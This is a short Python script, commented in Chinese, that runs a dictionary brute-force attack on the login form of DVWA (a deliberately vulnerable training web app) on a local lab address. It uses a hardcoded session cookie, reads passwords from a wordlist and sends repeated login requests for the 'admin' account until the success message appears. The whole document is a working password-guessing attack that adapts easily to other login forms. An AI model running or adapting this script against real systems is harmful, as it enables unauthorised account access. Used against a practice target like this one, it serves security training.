import requests

# ===== 配置区 =====
TARGET_URL = 'http://192.168.73.135/DVWA/vulnerabilities/brute/'
COOKIE = 'PHPSESSID=5hec33rjdbbjh4d6pbm10imae5; security=low'
# =================


def try_login(username, password):
    headers = {"Cookie": COOKIE}
    params = {"username": username, "password": password, "Login": "Login"}
    r = requests.get(TARGET_URL, params=params, headers=headers, timeout=5)
    return r


def main():
    username = "admin"
    # 1. 读取密码字典文件
    with open("passwords.txt", "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    # 2. 循环尝试
    for i, pwd in enumerate(passwords, 1):
        r = try_login(username, pwd)
        # 3. 判断
        # DVWA 成功时页面包含"Welcome to the password protected area admin"
        if "Welcome to the password protected area admin" in r.text:
            print(f"[+] 成功:{username}：{pwd}")
            return
        else:
            print(f"[-] 失败:{i}:{pwd}")
    print("[-] 字典跑完，未找到")


if __name__ == "__main__":
    main()
